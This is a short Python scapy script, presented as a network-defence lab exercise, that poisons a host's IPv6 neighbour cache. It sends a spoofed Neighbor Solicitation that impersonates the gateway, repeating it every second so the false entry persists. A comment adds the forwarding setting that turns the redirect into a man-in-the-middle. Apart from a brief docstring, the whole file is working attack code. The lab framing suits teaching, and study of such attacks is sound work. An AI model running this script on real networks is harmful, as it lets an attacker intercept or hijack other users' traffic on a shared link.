#!/usr/bin/env python3
"""
IPv6 neighbour-cache poisoning via a spoofed Neighbor Solicitation.

Practical Network Defense lab exercise (based on the RIPE NCC IPv6 Security
Training). IPv6 Neighbor Discovery has no authentication, so any host on the
local link can overwrite another host's neighbour cache and redirect its
traffic. Run this only inside the controlled virtual lab you own.

The defences that make this fail are listed in scripts/README.md.

Addresses use the RFC 3849 documentation prefix (2001:db8::/32) and a
placeholder MAC; set them to your own lab values before running.
"""
from scapy.all import IPv6, ICMPv6ND_NS, ICMPv6NDOptSrcLLAddr, send

GATEWAY      = "2001:db8:1382::1"        # host we impersonate (the victim's router)
VICTIM       = "2001:db8:1382::a"        # host whose cache we poison
ATTACKER_MAC = "aa:bb:cc:dd:ee:ff"       # our MAC: the victim's cache will point here

# We ask the victim for its own address while claiming, in the Source
# Link-layer option, that the gateway lives at our MAC.
pkt = (
    IPv6(src=GATEWAY, dst=VICTIM)
    / ICMPv6ND_NS(tgt=VICTIM)
    / ICMPv6NDOptSrcLLAddr(lladdr=ATTACKER_MAC)
)

# A single packet is overwritten by the next legitimate advertisement after
# ~15-30 s, so we resend once per second to keep the poisoned entry in place.
# (To relay the traffic instead of dropping it, i.e. a MITM, the attacker also
#  enables forwarding: sysctl -w net.ipv6.conf.all.forwarding=1)
send(pkt, loop=1, inter=1)
